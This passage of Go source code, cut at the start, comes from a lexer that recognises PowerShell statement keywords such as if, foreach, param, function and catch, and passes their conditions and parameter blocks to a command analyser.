	depth := 0
	for i := 0; i < len(s); i++ {
		switch c := s[i]; c {
		case '`':
			i++
		case '\'', '"':
			if j := strings.IndexByte(s[i+1:], c); j >= 0 {
				i += j + 1
			}
		case '(', '[', '{':
			depth++
		case ')', ']', '}':
			if depth > 0 {
				depth--
			}
		default:
			if c == sep && depth == 0 {
				return i
			}
		}
	}
	return -1
}

func psBlank(c byte) bool { return psSpace(c) || c == '\n' }

// keyword handles a statement keyword at the start of a statement. The
// keyword is not a command: its condition is analysed here and its blocks
// are read by word() as expression statements whose bodies are analysed.
// It reports false (and consumes nothing) for anything else.
func (lx *psLexer) keyword() bool {
	s := lx.s
	if lx.i+1 < len(s) && s[lx.i] == ':' && isIdentByte(s[lx.i+1]) {
		// A loop label (":outer foreach (...)") only names the loop for
		// break and continue; the keyword after it opens the statement.
		k := lx.i + 1
		for k < len(s) && isIdentByte(s[k]) {
			k++
		}
		for k < len(s) && psSpace(s[k]) {
			k++
		}
		if k >= len(s) || s[k] == ':' {
			return false
		}
		save := lx.i
		lx.i = k
		if lx.keyword() {
			return true
		}
		lx.i = save
		return false
	}
	j := lx.i
	for j < len(s) && (s[j] >= 'a' && s[j] <= 'z' || s[j] >= 'A' && s[j] <= 'Z') {
		j++
	}
	if j == lx.i || j-lx.i > 12 {
		return false
	}
	if j < len(s) && !(psBlank(s[j]) || s[j] == '(' || s[j] == '{' || s[j] == ';') {
		return false
	}
	k := j
	for k < len(s) && psBlank(s[k]) {
		k++
	}
	kw := strings.ToLower(s[lx.i:j])
	switch kw {
	case "if", "elseif", "while", "until", "switch", "for", "foreach":
		for k < len(s) && s[k] == '-' {
			// switch -Regex -File x (...), foreach -Parallel (...)
			for k < len(s) && !psBlank(s[k]) && s[k] != '(' {
				k++
			}
			for k < len(s) && psBlank(s[k]) {
				k++
			}
		}
		if k >= len(s) || s[k] != '(' {
			return false
		}
		end := psMatchClose(s, k, '(', ')')
		if end < 0 {
			return false
		}
		inner := s[k+1 : end-1]
		if kw == "foreach" {
			// foreach ($x in <pipeline>): the pipeline runs.
			if i := indexFold(inner, " in "); i >= 0 {
				inner = inner[i+4:]
			}
		}
		lx.a.sub(inner, PowerShell, OriginSubstitution, lx.depth+1, noFlow())
		lx.i = end
		return true
	case "else", "do", "try", "finally", "begin", "process", "end", "clean", "dynamicparam":
		if k >= len(s) || s[k] != '{' {
			return false
		}
		lx.i = k
		return true
	case "catch":
		for k < len(s) && s[k] == '[' {
			e := psMatchClose(s, k, '[', ']')
			if e < 0 {
				return false
			}
			k = e
			for k < len(s) && (psBlank(s[k]) || s[k] == ',') {
				k++
			}
		}
		if k >= len(s) || s[k] != '{' {
			return false
		}
		lx.i = k
		return true
	case "param":
		if k >= len(s) || s[k] != '(' {
			return false
		}
		end := psMatchClose(s, k, '(', ')')
		if end < 0 {
			return false
		}
		// Default values may run commands: $d = (Get-Location).
		lx.a.sub(s[k+1:end-1], PowerShell, OriginSubstitution, lx.depth+1, noFlow())
		lx.i = end
		return true
	case "function", "filter":
		// function Name [(params)] { body }: the body is read by word().
		for k < len(s) && !psBlank(s[k]) && s[k] != '{' && s[k] != '(' {
			k++
		}
		for k < len(s) && psBlank(s[k]) {
			k++
		}
		if k < len(s) && s[k] == '(' {
			end := psMatchClose(s, k, '(', ')')
			if end < 0 {
				return false
			}
			k = end
			for k < len(s) && psBlank(s[k]) {
				k++
			}
		}
		if k >= len(s) || s[k] != '{' {
			return false
		}
		lx.i = k
		return true
	case "throw", "return", "exit":
		// throw, return and exit take a pipeline: "throw 'x'" is a value,
		// "return Remove-Item x" runs Remove-Item. Only the keyword goes.
		lx.i = j
		return true
	case "break", "continue":
		// An optional loop label follows; it is not a command.
		lx.i = j
		lx.b.cur.expr = true
		return true
	}
	return false
}
